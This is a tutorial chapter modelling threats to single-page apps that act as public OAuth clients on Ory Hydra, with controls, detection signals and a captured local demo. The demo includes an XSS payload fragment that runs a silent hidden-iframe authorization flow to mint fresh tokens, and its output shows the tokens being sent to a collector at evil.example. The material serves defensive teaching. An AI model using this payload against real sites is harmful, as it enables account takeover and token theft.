#iam-ory #threat-models #hydra

# Threat model: public single-page apps

> [!abstract] What you will learn
> - What changes when the OAuth client is JavaScript running in the user's browser: no secret, tokens inside the page's origin, and an authorization server session that anyone running code in that origin can use.
> - The four attack scenarios of RFC 10017 (OAuth 2.0 for Browser-Based Applications) and why the third, silently obtaining a *fresh* set of tokens, defeats every in-browser defence.
> - The trust boundaries of a browser-only client, including the one that does not exist: between the application's own code and injected code.
> - Fifteen attack vectors with impact, controls, detection signals and residual risks, in the eight-part format.
> - What Ory Hydra v26.2.0 does for a public client: PKCE (Proof Key for Code Exchange) enforcement, CORS (cross-origin resource sharing) per client, refresh token rotation with reuse detection, consent skipping for HTTPS redirect URIs, and two gaps against RFC 10017.
> - A captured attack in headless Chrome: one reflected XSS (cross-site scripting) bug steals the stored tokens, runs a hidden-iframe flow for new ones, and keeps access after the SPA logs out, until an administrator revokes the consent.

## Scope and the system being modelled

This model covers the **browser-based OAuth client** of RFC 10017 §6.3: a single-page app (SPA) whose JavaScript runs the authorization code flow with PKCE itself, exchanges the code at the token endpoint with `fetch`, keeps the access and refresh tokens in the browser, and calls APIs directly. It is a **public client**: it has no secret, because anything shipped to a browser can be read by its user (RFC 10017 §6.3.3.1).

It builds on [[03 - Threat Model - OAuth Clients]] and covers only what is different. The alternatives that move tokens out of the browser are [[06 - Threat Model - Backend for Frontend]] and the patterns compared in [[10 - Tokens vs Sessions]]. Where tokens can be stored in a browser, and what each storage choice buys, is the subject of [[14 - Threat Model - Token Storage in Browsers and Mobile]].

**The system.** The Invoices SPA is served as static files from `app.example.com`. It is registered in Ory Hydra (`auth.example.com`) as client `spa` with `token_endpoint_auth_method: none`, one exact redirect URI `https://app.example.com/callback`, the `refresh_token` grant, and `allowed_cors_origins: ["https://app.example.com"]`. It requests `openid offline_access invoices:read`, stores tokens in `localStorage`, and calls `api.example.com`. Asha signs in through Hydra's login UI, which keeps her signed in at `auth.example.com` (Hydra's `ory_hydra_session` cookie, `remember: true`).

> [!info] Standard versus implementation
> RFC 10017 was published in August 2026 as Best Current Practice 212. Its §6.3.4.3 summary of this architecture is blunt: "This architecture is not recommended for business applications, sensitive applications, and applications that handle personal data." This chapter models the architecture anyway, because SPAs built this way exist, and because seeing exactly what fails is the best argument for the alternatives.

## 1. Assets

| ID | Asset | Why it matters |
|---|---|---|
| A1 | Access tokens in the browser | Bearer credentials for Asha's invoices, usable from anywhere until they expire (Hydra's default `ttl.access_token` is 1 hour). |
| A2 | Refresh tokens in the browser | Long-lived (default `ttl.refresh_token` 720 hours) and redeemable with nothing but `client_id=spa`, because a public client has no credential. |
| A3 | Asha's session at the authorization server | Lets *any* code in the SPA's origin get new codes silently (`prompt=none`), without the stored tokens. |
| A4 | The SPA's origin and the integrity of its JavaScript | The client's only identity is "code running at `https://app.example.com` that receives the redirect". Whoever runs script there *is* the client. |
| A5 | Per-login state in the browser: PKCE verifier, `state`, `nonce` | Binds the redirect back to the tab that started the flow. |
| A6 | Asha's remembered consent for `spa` | Lets authorization requests complete with no user interaction. |
| A7 | The data the API returns into the page | Even without tokens, script in the page can read whatever the SPA can read. |

## 2. Actors

**Legitimate actors.** Asha and her browser; the static host or CDN (content delivery network) that serves the SPA; Hydra; the API; the developers and the build pipeline that produce the JavaScript bundle.

**Threat actors.**

| Actor | Position and capability |
|---|---|
| Mallory with an XSS foothold | Gets JavaScript to run in the SPA's origin: a reflected or stored injection, a DOM-based bug, a markdown renderer that allows HTML. RFC 10017 §5: "the *malicious JavaScript code has the same privileges as the legitimate application code*". |
| A compromised dependency or third-party script | An npm package, an analytics tag, a chat widget or a CDN-hosted library that turns malicious. Same capability as XSS, for every user at once. |
| A malicious or compromised browser extension | Can read pages and storage of sites it has permission for. Outside anything the SPA controls. |
| Malware on Asha's device | Reads the browser profile from disk. RFC 10017 §8.6 notes "there is no guarantee that browser storage is encrypted at rest". |
| Mallory as a web attacker | Runs `evil.example`, sends links, can start authorization requests with `client_id=spa` from her own pages, but cannot read responses meant for `app.example.com`. |
| Mallory on the network | As in the client model; TLS is assumed intact. |

## 3. Trust boundaries

```mermaid
flowchart LR
    subgraph DEV["Zone: build and hosting"]
        CI["Build pipeline and dependencies"]
        CDN[("Static host or CDN")]
    end
    subgraph BR["Zone: Asha's browser"]
        subgraph ORIG["Origin https://app.example.com: NO boundary inside"]
            APPJS["SPA code"]
            INJ["Injected or third-party code"]
            LS[("localStorage, sessionStorage, memory")]
        end
        HC[("Hydra cookie for auth.example.com")]
        EVP["Pages from evil.example"]
    end
    subgraph AS["Zone: identity"]
        HP["Hydra public API"]
        HA["Hydra admin API"]
    end
    API["api.example.com"]
    EV(["Mallory's server"])
    CI -->|"F1 bundle"| CDN
    CDN -->|"F2 HTML and JavaScript"| APPJS
    APPJS -->|"F3 redirect or hidden iframe to authorize"| HP
    HP -.->|"F4 303 with code to /callback, same origin"| APPJS
    HC -.->|"F5 sent with every authorize request"| HP
    APPJS -->|"F6 fetch POST /oauth2/token, CORS"| HP
    APPJS <-->|"F7 tokens"| LS
    APPJS -->|"F8 fetch with Bearer token, CORS"| API
    INJ <-->|"F9 same privileges as SPA code"| LS
    INJ -->|"F10 exfiltration"| EV
    EV -->|"F11 refresh and API calls from anywhere"| HP
    EVP -.->|"F12 links into the SPA"| APPJS
```

| Boundary | Between | Flows | What must be verified, and by whom |
|---|---|---|---|
| B1 | Build pipeline and host to the browser | F1, F2 | That the code the browser runs is the code you wrote: dependency review, Subresource Integrity (SRI) for third-party files, a strict Content Security Policy (CSP) |
| B2 | The SPA's origin and every other origin | F12, and every response | The browser's same-origin policy keeps `evil.example` from reading the SPA's storage or frames ([[02 - Origins, Sites and the Same-Origin Policy]]) |
| — | SPA code and injected code in the same origin | F9 | **Nothing.** There is no boundary here. RFC 10017 §5: malicious code "is not isolated from the main application's code in any way" |
| B3 | Browser and Hydra | F3 to F6 | Hydra checks `client_id`, the exact redirect URI and PKCE; it cannot tell the SPA's code from injected code, because both send the same requests with the same cookie |
| B4 | Browser and API | F8 | Token validity, audience and scope; CORS decides which origins can *read* responses, not who can send requests |
| B5 | Anywhere on the internet and Hydra's token endpoint | F11 | Only `client_id` and the refresh token. A public client's tokens carry no proof of who presents them |
| B6 | Browser storage and the device | — | The operating system's file permissions; nothing in the SPA's control |

The missing boundary is the whole story. A confidential client keeps its secret and its tokens on the far side of a network boundary from the browser. A browser-only client puts everything (the code, the tokens, the PKCE verifier, the redirect target and an authorization server session) in one zone, and any script that gets into that zone has the client's full authority.

## 4. Attack vectors

| ID | Boundary, STRIDE (spoofing, tampering, repudiation, information disclosure, denial of service, elevation of privilege) | Attack vector |
|---|---|---|
| T1 | —, B5; I, S | **Single-execution token theft** (RFC 10017 §5.1.1). Injected code reads the tokens from storage and sends them to Mallory, who uses them from her own machine. Captured in step 2. |
| T2 | —, B5; I, S | **Persistent token theft** (§5.1.2). Injected code sends the tokens every few seconds, so Mallory always has the latest pair, and can stop the SPA from using its refresh token so that rotation never detects reuse. |
| T3 | —, B3; S, E | **Acquisition of new tokens** (§5.1.3). Injected code opens a hidden iframe to the authorization endpoint with `prompt=none` and its own PKCE pair. Asha's Hydra session and remembered consent make it complete silently, the code lands on the same-origin `/callback`, and the script reads it from the frame and exchanges it. Mallory gets a new, independent grant. Captured in steps 2 to 6. |
| T4 | —, B4; S | **Proxying requests through the browser** (§5.1.4). Injected code simply calls the API with the SPA's token while the page is open. No architecture prevents this; it is also possible against cookie sessions. |
| T5 | B1; T | **Supply-chain compromise.** A dependency or third-party script becomes malicious. Every user runs T1 to T4 at once, without any injection bug in your code. |
| T6 | B5; S | **Refresh token use from anywhere.** A stolen refresh token is redeemed by Mallory's server with only `client_id=spa`. CORS does not apply to non-browser callers. Captured in step 4. |
| T7 | B3; S | **Refresh token lifetime that never ends.** Each rotation gives the new refresh token a full new lifetime, so a thief who refreshes regularly keeps access indefinitely. Captured in step 6: the expiry moved forward by the 3 seconds between issuance and refresh. |
| T8 | B3; S | **Logout that leaves tokens alive.** The SPA's logout clears its storage and revokes the refresh token it knows about, but the grant from T3 is separate, and Hydra's own logout revokes no tokens ([[08 - Logout in Hydra]]). Captured in step 6. |
| T9 | B3; S, I | **Code interception or injection.** Without PKCE, a code that leaks (through `Referer`, history, an open redirector on the SPA's origin, or a browser extension) is redeemable by anyone with `client_id=spa`; or Mallory injects her own code (login CSRF). |
| T10 | B2, B3; S | **Client impersonation by other sites.** Any site can send Asha to Hydra with `client_id=spa`. The code still goes only to the registered redirect URI, so this is harmless unless the SPA's origin leaks the URL or runs Mallory's script, at which point it becomes T3. |
| T11 | B4; I | **Tokens or claims exposed to the page.** ID tokens with more claims than the SPA needs, or access tokens readable by every script on the page, disclose personal data to whatever runs there (RFC 10017 §9.1). |
| T12 | B3; E | **Over-broad tokens.** The SPA requests every scope it might ever need, and tokens are not audience-restricted, so a stolen token works at every API. |
| T13 | B3; S | **Clickjacking of login or consent.** The login and consent pages can be framed by `evil.example`, and Asha is tricked into approving. Your login and consent UI must send frame protection; Hydra's own endpoints only redirect. |
| T14 | B5; D | **Forced logout.** Mallory uses a stolen refresh token once; the next refresh by the SPA is detected as reuse and the whole grant is revoked, logging Asha out. Captured in step 5. A nuisance, and also the moment theft becomes visible. |
| T15 | B6, B5; I, S | **Theft from the browser profile.** Malware on Asha's device, or an extension with access to the SPA's origin, reads the tokens from `localStorage` or the profile on disk and sends them to Mallory, who uses them as in T6. No bug in the SPA is needed (RFC 10017 §8.6). [[14 - Threat Model - Token Storage in Browsers and Mobile]] compares the storage choices. |

## 5. Impact

| Vector | Impact |
|---|---|
| T1, T6 | API access as Asha from Mallory's machine, for the access token's lifetime, and with the refresh token until it is revoked, rotated by the SPA (detected reuse), or expires. |
| T2 | As T1, but rotation no longer helps: Mallory always holds the newest refresh token, and can keep the SPA from ever presenting it. |
| T3 | A complete, independent set of tokens, created by Hydra exactly as for the real SPA, unaffected by anything the SPA does with its own tokens. With T7 it lasts as long as Mallory keeps refreshing. |
| T4 | Anything the SPA can do, while the page is open. |
| T5 | T1 to T4 for every user, at the same time. |
| T8 | Asha believes she has logged out; Mallory's grant keeps working. |
| T9 | Account takeover through a single leaked code. |
| T10 | None while the SPA's origin is clean: the code still goes only to the registered redirect URI. If the origin leaks URLs or runs Mallory's script, it becomes T3, with T3's impact. |
| T11, T12 | Personal data disclosure; one stolen token is a key to several APIs. |
| T13 | Grants Asha did not intend. |
| T14 | Asha is logged out; mild, but it also destroys the evidence trail unless reuse events are logged. |
| T15 | As T1 and T6, for every SPA whose tokens sit in that profile. |

## 6. Controls

| Vector | Control | Enforced at | Testable statement |
|---|---|---|---|
| All | **Do not keep tokens in the browser for sensitive applications.** Use a backend-for-frontend (BFF), which is a confidential client and gives the browser only an `HttpOnly` cookie, or, for a single-domain app, plain cookie sessions without OAuth in the browser at all (RFC 10017 §6.1, §7.1). This removes T1, T2, T3's token extraction, T6, T7 and T8 from the browser. | Architecture | No `access_token` or `refresh_token` anywhere in the browser's storage. |
| T1 to T5 | Prevent script injection: context-aware output encoding, a strict nonce- or hash-based CSP, Trusted Types where possible, no inline event handlers, SRI on every third-party file, a minimal and reviewed dependency set. These are RFC 10017 §5's "proactive measures". | B1, browser | A CSP report shows zero violations from production traffic; the reflected payload in step 2 is blocked under the CSP ([[07 - XSS, Clickjacking and CSP]] shows a nonce CSP blocking the same kind of payload). |
| T9 | PKCE `S256` for every flow; `oauth2.pkce.enforced_for_public_clients: true` (or `enforced: true`) in Hydra; `state` checked against `sessionStorage`. | Hydra (B3), SPA | An authorization request from `spa` without `code_challenge` fails ([[12 - OAuth Attacks and the Security BCP]] step 8). |
| T1, T6, T7, T15 | Short token lifetimes for the SPA client through per-client lifespans (`authorization_code_grant_access_token_lifespan`, `refresh_token_grant_access_token_lifespan`, `refresh_token_grant_refresh_token_lifespan`, set with `PUT /admin/clients/{id}/lifespans`). Better: do not issue refresh tokens to the SPA at all (do not allow `offline_access`), and rely on short Hydra sessions for renewal. | Hydra (B3) | Introspection of a new SPA access token shows `exp` minutes, not an hour, after `iat`. |
| T7 | RFC 10017 §6.3.2.3 requires that a rotated refresh token not outlive the original. Hydra v26.2.0 does not do this (step 6). Compensate with a short per-client refresh token lifespan, which bounds *idle* time, and with session-bound revocation (next row), which bounds *total* time. | Hydra configuration, operations | The longest-lived SPA grant in Hydra is younger than your maximum session age. |
| T3, T8 | Tie the SPA's grants to Asha's session: when she logs out (or her account is disabled, or her password changes), your logout handling calls `DELETE /admin/oauth2/auth/sessions/consent?subject=…&client=spa`, which revoked every token in step 6, and `DELETE /admin/oauth2/auth/sessions/login?subject=…` to end the Hydra session that powers silent flows. RFC 10017 §6.3.2.3: authorization servers "SHOULD link the lifetime of the refresh token to the user's authenticated session". | Your login and consent app, admin API | After logout, introspection of every token issued to `spa` for Asha returns `active: false`. |
| T3 | Keep Hydra login sessions short (`remember_for` in the login accept call) so silent flows stop working soon after Asha leaves. RFC 10017 §6.3.4.2.3 considers blocking iframes or forcing consent on every flow and recommends neither: the first is bypassed with pop-ups, the second causes "consent fatigue". | Login UI | A `prompt=none` request returns `login_required` after the chosen idle period. |
| T11, T12 | Minimal scopes; an audience per API; ID tokens without unused claims. | Hydra, API | A token for the invoices API is refused by every other API. |
| T6 | CORS on Hydra with explicit `serve.public.cors.allowed_origins` and per-client `allowed_cors_origins`. This does not stop T6 (servers ignore CORS) but stops other websites from *reading* token responses in Asha's browser. Never enable public CORS with an empty origin list: Hydra then allows every origin ([[05 - CORS]]). | Hydra (B3) | Step 7: no `Access-Control-Allow-Origin` for `evil.example`. |
| T13 | `Content-Security-Policy: frame-ancestors 'none'` (and `X-Frame-Options: DENY`) on the login and consent UI. | Login and consent UI | Framing the consent page from another origin fails. |
| T10 | Exact redirect URI matching in Hydra, one registered HTTPS redirect URI for `spa`, and no open redirector or third-party content on the SPA's origin, so a request started elsewhere can only deliver its code back to the SPA's own `/callback`. | Hydra (B3), SPA | An authorization request with `client_id=spa` and any other redirect URI ends on Hydra's error page ([[03 - Threat Model - OAuth Clients]] step 3 shows the refusal). |
| T14 | Treat a reuse event as a theft incident, not a glitch: log it, revoke Asha's consent sessions for `spa`, and ask her to sign in again. The forced logout itself is the price of reuse detection and is accepted. | Operations, your login and consent app | A reused refresh token in a test produces an alert and an incident record (step 5 shows the event Hydra returns). |
| T2, T6 | Sender-constrained tokens (DPoP, Demonstrating Proof of Possession, RFC 9449) with a non-extractable key would make stolen tokens useless elsewhere, though not T3 (the attacker binds fresh tokens to her own key, §5.2.2). Not available in Hydra v26.2.0. | — | Not testable on Hydra v26.2.0; see residual risks. |

> [!danger] Production-critical: every in-browser defence fails against T3
> Moving tokens into a Web Worker, a closure or memory protects the *stored* tokens. It does nothing against injected code that starts its own flow. RFC 10017 §5.1.3: "There are no practical security mechanisms for frontend applications that counter this attack scenario." Step 2 of the demo is this attack, against a Hydra configured with PKCE enforcement and strict CORS. The only real controls are keeping script out of the origin, keeping tokens out of the browser (BFF), and limiting how long a silently obtained grant can live.

## 7. Detection signals

| Vector | Signal | Source |
|---|---|---|
| T1, T2, T6, T14 | "The refresh token was already used": a refresh token presented twice. Hydra revokes the grant and returns `invalid_grant` (step 5). This is the strongest theft signal a public client produces. | Hydra token endpoint errors; `OAuth2TokenExchangeError` span events |
| T6 | Token requests for `spa` that carry no `Origin` header or a non-browser `User-Agent` (Mallory's server in step 4 sent neither); requests for `spa` from networks Asha has never used | Hydra's request log at `log.level: info`: each entry's `http_request` carries the remote address and the request headers, with sensitive ones redacted (`oryx/logrusx/helper.go`, `WithRequest`); or the gateway's access log |
| T3 | Two concurrent grants for the same subject and client, one created by a `prompt=none` request seconds after the user loaded a page with unusual parameters | Hydra consent sessions (`GET /admin/oauth2/auth/sessions/consent?subject=…`); `OAuth2ConsentAccepted` events |
| T1 to T5 | CSP violation reports, especially `script-src` violations on pages that reflect input | The CSP reporting endpoint |
| T5 | A change in the hash of a third-party script; SRI failures in browser reports | Build pipeline, CSP and SRI reports |
| T4 | API calls with patterns the SPA never makes (bulk exports, unusual endpoints) under one user's token | API access logs by `client_id` and `sub` |
| T7, T12 | Grants for `spa` older than your maximum session age; grants whose scopes include scopes the SPA never uses; API refusals for the wrong `aud` | A periodic report from `GET /admin/oauth2/auth/sessions/consent?subject=…` (each consent session carries `handled_at` and its granted scopes); API rejection logs |
| T8 | Tokens for `spa` still used or introspected as active for a subject after that subject logged out | API access logs joined with your logout events |
| T9 | Token requests for `spa` failing on the PKCE verifier, or authorization requests rejected for a missing `code_challenge`; "The authorization code has already been used" | Hydra error logs; `OAuth2TokenExchangeError` span events |
| T10 | Authorization requests for `spa` rejected because the `redirect_uri` does not match the registration | Hydra error log for `/oauth2/auth` |
| T11, T15 | `connect-src` CSP violation reports: script in the page trying to send data to an origin the SPA never calls; token use for `spa` from networks Asha has never used | The CSP reporting endpoint; API and Hydra request logs by source network |
| T13 | `frame-ancestors` violation reports from the login and consent UI | The CSP reporting endpoint of the login and consent UI |

## 8. Residual risks

| Risk | Why it remains | Who accepts it |
|---|---|---|
| Any successful script injection yields fresh, independent tokens | RFC 10017 §5.1.3; inherent to browser-only clients | The product owner, by choosing this architecture over a BFF |
| Stolen tokens are bearer tokens | Hydra v26.2.0 implements neither DPoP nor mutual-TLS binding ([[04 - Sender-Constrained Tokens - DPoP and mTLS]]) | The API owner, through token lifetimes |
| Refresh tokens can be kept alive indefinitely by regular use | Hydra gives each rotated refresh token a full new lifetime, contrary to RFC 10017 §6.3.2.3 (step 6) | The platform owner, until fixed upstream; compensated by session-bound revocation |
| Hydra's logout does not revoke tokens | Your logout handling must call the admin API (step 6) | The platform owner |
| Hydra answers CORS on the authorization endpoint | Step 7 shows `Access-Control-Allow-Origin` on `/oauth2/auth`, where RFC 9700 §2.6 says CORS "MUST NOT be supported". The response is a redirect, so the practical impact is small. | The platform owner |
| Malware and extensions read tokens from the profile | Outside the application's control (RFC 10017 §8.6) | Accepted; reduced by short lifetimes |
| Proxying through the open page | Unavoidable in any architecture (§5.1.4) | Accepted |

## Verifying it: one XSS against a hardened Hydra

The demo builds the system above with a deliberate reflected XSS bug in the SPA's search page, then lets Mallory's payload run. Hydra is configured as well as v26.2.0 allows for a public client: production mode with TLS, `oauth2.pkce.enforced_for_public_clients: true`, public CORS limited to the SPA's origin, and the client's own `allowed_cors_origins`. Everything runs locally: Hydra on ports 22250 and 22251, a toy Go program (`kit/`) that serves the login and consent UI (22252), the SPA (22253) and Mallory's collector at `evil.example` (22254), and headless Chrome with a persistent profile, so Hydra's cookie and the SPA's `localStorage` survive between Asha's two visits. `mallory.py` then plays Mallory's server and the administrator.

> [!warning] Toy code
> `kit/main.go` contains an intentional XSS vulnerability (`/search` reflects its query unescaped) and auto-submits the login and consent forms so headless Chrome can stand in for Asha's clicks. It exists only to be attacked on `127.0.0.1`.

The payload (`payload.html`) does exactly two things: it sends the stored tokens to `evil.example` (T1), and it runs a silent flow in a hidden iframe with its own PKCE pair, reads the code from the same-origin frame, exchanges it with `fetch`, and sends the new tokens to `evil.example` (T3). The core of the second part, condensed (the full polling loop is in `payload.html`):

```javascript
f.src = AS + "/oauth2/auth?" + new URLSearchParams({client_id: "spa", response_type: "code", prompt: "none",
  scope: "openid offline_access invoices:read", redirect_uri: RU, state: "mallory-state-0123456789",
  code_challenge: c, code_challenge_method: "S256"});
// ...poll until the frame lands on https://app.example.com/callback, then:
code = new URL(f.contentWindow.location.href).searchParams.get("code");
const t = await (await fetch(AS + "/oauth2/token", {method: "POST", body: new URLSearchParams({
  grant_type: "authorization_code", client_id: "spa", code, redirect_uri: RU, code_verifier: v})})).json();
```

```bash
cd "demos/08-threat-models/04-public-spa"
./run.sh        # needs ../../bin/hydra (demos/build-ory.sh) or ORY_BIN=/path/to/dir, plus google-chrome
```

Output (Ory Hydra v26.2.0, Google Chrome 148.0.7778.178 headless, Go 1.27.4, Python 3.13, captured 2026-11-29; a second run produced identical output except for the token values and the `exp` timestamps, which are random and time-dependent):

```text
Version:    v26.2.0
Google Chrome 148.0.7778.178 
registered public client "spa": HTTP 201
== 1. Asha opens https://app.example.com:22253/ and signs in (code flow with PKCE, tokens in localStorage)
  page state: data-app="signed-in" 
  [ui] login accepted for asha (client spa), remember=true
  [ui] consent screen shown to asha for client spa (skip=false), redirect_uri https://app.example.com:22253/callback
  [ui] consent granted by the user: asha -> client spa, scopes [openid offline_access invoices:read], redirect_uri https://app.example.com:22253/callback
== 2. Later, Asha follows Mallory's link: /search?q=<payload.html> (a reflected XSS)
  page state: data-xss="done" 
  [evil.example] received existing tokens from localStorage: access_token=ory_at_UrF3_wa... refresh_token=ory_rt_MUHTRAd...
  [ui] login skipped: existing Hydra session for asha (client spa)
  [ui] consent skipped (Hydra says skip=true): asha -> client spa, scopes [openid offline_access invoices:read], redirect_uri https://app.example.com:22253/callback
  [evil.example] received fresh tokens from a silent flow in a hidden iframe: access_token=ory_at_8IfLvPR... refresh_token=ory_rt_0JKPxXw...
== 3. What arrived at evil.example, checked with Hydra's introspection endpoint
  existing access token: {"active": true, "sub": "asha", "client_id": "spa", "token_use": "access_token"}
  fresh access token:    {"active": true, "sub": "asha", "client_id": "spa", "token_use": "access_token"}
  same grant?             no, different refresh tokens: ory_rt_MUHTRAd... vs ory_rt_0JKPxXw...
== 4. Mallory redeems the stolen refresh token from her own machine (no Origin header, no browser)
  HTTP 200, new access token ory_at_gNpBsnA...: {"active": true, "sub": "asha", "client_id": "spa", "token_use": "access_token"}
== 5. Later, Asha's SPA refreshes with the refresh token it still holds (Origin: app)
  HTTP 400 invalid_grant: on request, or was issued to another client. The refresh token was already used.
  Mallory's token from step 4 now: {"active": false, "sub": null, "client_id": null, "token_use": null}
== 6. The tokens from the silent iframe flow are a separate grant
  fresh access token: {"active": true, "sub": "asha", "client_id": "spa", "token_use": "access_token"}
  Asha logs out of the SPA, which revokes its own refresh token: HTTP 200
  fresh access token after Asha's logout: {"active": true, "sub": "asha", "client_id": "spa", "token_use": "access_token"}
  Mallory refreshes the fresh refresh token 3 s later: HTTP 200; new access token {"active": true, "sub": "asha", "client_id": "spa", "token_use": "access_token"}
  refresh token expiry moved by 3 s (old exp 1798539179, new exp 1798539182)
  admin revokes Asha's consent sessions for client spa: HTTP 204
  Mallory's newest access token: {"active": false, "sub": null, "client_id": null, "token_use": null}
  Mallory's newest refresh token: {"active": false, "sub": null, "client_id": null, "token_use": null}
== 7. Hydra's CORS answers (public CORS enabled, allowed_origins: [app], client allowed_cors_origins: [app])
  preflight for the token endpoint, Origin: evil   HTTP 204, Access-Control-Allow-Origin: (none)
  token request, Origin: evil                      HTTP 400, Access-Control-Allow-Origin: (none)
  token request, Origin: app                       HTTP 400, Access-Control-Allow-Origin: https://app.example.com:22253
  authorization endpoint, Origin: app              HTTP 303, Access-Control-Allow-Origin: https://app.example.com:22253
```

### Reading the output

- **Step 1** is a correct public-client login: PKCE, `state`, exact redirect URI, a consent screen on first use. The login UI asked Hydra to remember the login (`remember: true`) and the consent (`remember: true`), as most real login UIs do.
- **Step 2, T1 and T3 in one page load.** The first `[evil.example]` line is the stored tokens (T1). Then the hidden iframe hit Hydra with `prompt=none`: Hydra reported an existing login session (`skip`), and for the consent, Hydra itself said `skip=true`. Hydra offers that skip for a public client only when its redirect URI is HTTPS, or plain HTTP to a `localhost` name or loopback address (`consent/strategy_default.go`, `requestConsent`, which quotes RFC 8252 §8.6 and treats an HTTPS redirect URI as proof of the client's identity). Here that proof is worthless, because the attacker runs inside the very origin the redirect URI points to. The second `[evil.example]` line is a fresh token pair. No user interaction happened and nothing on screen changed.
- **Step 3.** Hydra cannot tell the two apart: both are valid `spa` tokens for `asha`. The refresh tokens differ, so they belong to different grants.
- **Step 4, T6.** Mallory's script redeemed the stolen refresh token without an `Origin` header and without any client credential. CORS and PKCE play no part in a refresh.
- **Step 5, rotation works as designed, and T14.** When the SPA later presented the same refresh token, Hydra saw it for the second time, refused it ("The refresh token was already used") and revoked the grant, including Mallory's token from step 4. This is RFC 9700 §4.14.2 reuse detection. It stopped T1, logged Asha out, and would not have stopped T2, where Mallory keeps the SPA from presenting the old token.
- **Step 6, T3 and T8.** The iframe grant was untouched by step 5 and by the SPA's logout, because the SPA never knew that grant existed. Mallory's refresh 3 seconds later produced a refresh token whose expiry was 3 seconds later than the old one: a sliding lifetime, which RFC 10017 §6.3.2.3 forbids ("MUST NOT, upon issuing a rotated refresh token, extend the lifetime of the new refresh token beyond the lifetime of the initial refresh token"). Only the administrator's `DELETE /admin/oauth2/auth/sessions/consent?subject=asha&client=spa` ended it: both of Mallory's newest tokens became inactive at once. That call is the control for T3 and T8, and your logout handling has to make it.
- **Step 7.** The preflight from `evil.example` got no `Access-Control-Allow-Origin`, and neither did the token request, so a page on another origin cannot read token responses. The SPA's origin was allowed, as intended. The last line shows Hydra also answering CORS on the authorization endpoint, which RFC 9700 §2.6 says it must not do; the response is a `303` redirect, so this is a small deviation rather than an exploitable hole.

> [!question] Verify against current documentation
> The refresh token lifetime behaviour, the absence of DPoP, and the CORS handling describe Ory Hydra v26.2.0. Check the changelog of the version you deploy; RFC 10017 is new, and authorization servers are adopting its refresh token rules.

## How it looks in Ory

| RFC 10017 or RFC 9700 expectation for browser-based clients | Hydra v26.2.0 | Evidence |
|---|---|---|
| PKCE required and enforced for public clients (§6.3.2.1) | Available; off by default; `oauth2.pkce.enforced_for_public_clients: true` turns it on | [[12 - OAuth Attacks and the Security BCP]] step 8 |
| No shared secret required from SPAs (§6.3.3.1) | `token_endpoint_auth_method: none`; a public client cannot use `client_credentials` | [[02 - Roles, Clients and Client Authentication]] |
| Exact redirect URI matching (§6.3.3.2.1) | Yes | [[02 - Clients, Redirect URIs, Scopes and Lifetimes]] |
| CORS on the token endpoint, per client (§6.3.3.4) | Yes: global `serve.public.cors.allowed_origins` plus per-client `allowed_cors_origins`; an empty global list allows every origin | Step 7; [[05 - CORS]] |
| No CORS on the authorization endpoint (RFC 9700 §2.6) | CORS headers are sent there too | Step 7 |
| Refresh token rotation or sender-constraint (§6.3.2.3) | Rotation with reuse detection that revokes the grant | Step 5 |
| Rotated refresh token must not outlive the original (§6.3.2.3) | Not met: each rotation restarts the lifetime | Step 6; [[14 - Access, ID and Refresh Tokens]] |
| Refresh token lifetime linked to the user's session (§6.3.2.3, SHOULD) | Not automatic; logout revokes no tokens; revoke consent sessions through the admin API | Step 6; [[08 - Logout in Hydra]] |
| Sender-constrained tokens (§9.2) | No DPoP, no mTLS binding | [[04 - Sender-Constrained Tokens - DPoP and mTLS]] |
| Consent skipping for public clients (RFC 10017 §6.3.3.2; Hydra's code cites RFC 8252 §8.6) | Offered only for HTTPS redirect URIs, or plain HTTP to a `localhost` name or loopback address; the consent app decides | Step 2; `consent/strategy_default.go` |

The configuration that matches this chapter's controls, for a Hydra that must serve a browser-only client:

```yaml
oauth2:
  pkce:
    enforced_for_public_clients: true   # or enforced: true for every client
serve:
  public:
    cors:
      enabled: true
      allowed_origins:
        - https://app.example.com       # never leave this list empty when CORS is enabled
```

and for the client: `allowed_cors_origins` set to the SPA's origin, short per-client lifespans through `PUT /admin/clients/spa/lifespans`, and `offline_access` left out of its `scope` unless refresh tokens are truly needed.

## Security review checklist

- [ ] The decision to keep tokens in the browser instead of using a BFF is written down, with its owner, for this application's data.
- [ ] The SPA sends a strict nonce- or hash-based CSP with a reporting endpoint, every third-party file has SRI, and production shows no `script-src` violations.
- [ ] Hydra has `oauth2.pkce.enforced_for_public_clients: true` (or `enforced: true`); an authorization request from `spa` without `code_challenge` fails.
- [ ] `spa` has exactly one HTTPS redirect URI, and its origin has no open redirector.
- [ ] Introspection of a new `spa` access token shows an `exp` minutes after `iat`; refresh tokens are issued to `spa` only if truly needed, with a short per-client lifespan.
- [ ] Logout calls `DELETE /admin/oauth2/auth/sessions/consent` for the subject and `spa`, and `DELETE /admin/oauth2/auth/sessions/login`; afterwards every token issued to `spa` for that subject introspects as `active: false`.
- [ ] `serve.public.cors.allowed_origins` and the client's `allowed_cors_origins` list only the SPA's origin; a preflight from `evil.example` gets no `Access-Control-Allow-Origin`.
- [ ] The login and consent UI sends `frame-ancestors 'none'`; framing it from another origin fails.
- [ ] Scopes are minimal, each API has an audience, and a token for one API is refused by the others.
- [ ] A refresh token reuse event raises an alert that someone handles as a theft incident.

## Key takeaways

- A browser-only OAuth client has no boundary between its own code and injected code. Any script in its origin has its full authority.
- RFC 10017's most dangerous scenario is not stealing tokens but obtaining new ones with a silent flow. It works against PKCE, strict CORS, rotation and token isolation, as the demo shows against a hardened Hydra.
- Refresh token rotation with reuse detection stops naive theft (step 5), but not persistent theft or a separate grant.
- Hydra v26.2.0 restarts the refresh token lifetime on each rotation and does not revoke tokens at logout. Bound grants yourself: short per-client lifespans and consent-session revocation at logout.
- CORS decides which origins can read responses in a browser. It is not authentication, and it does nothing against a server holding a stolen refresh token.
- For business applications, sensitive applications and anything with personal data, use a BFF or plain cookie sessions instead.

## Common misconceptions

- **"PKCE makes public clients safe."** PKCE stops a *leaked code* from being redeemed by someone else. It does not stop injected script, which generates its own PKCE pair and runs its own flow (T3).
- **"Keeping tokens in memory or a Web Worker fixes XSS."** It protects the stored tokens. Injected code obtains fresh ones from the authorization server instead (RFC 10017 §8).
- **"Our CORS policy only allows our origin, so nobody else can use our tokens."** CORS is enforced by browsers on reading responses. Mallory's server redeemed a stolen refresh token without any `Origin` header (step 4).
- **"Refresh token rotation means a stolen refresh token is useless."** Only if the legitimate client presents the old token again before the thief stops using it. Persistent theft and silently obtained grants bypass it.
- **"Logging out of the SPA ends access."** It ends the SPA's own grant. The silently obtained grant in step 6 survived until an administrator revoked the consent.

## Self-check questions

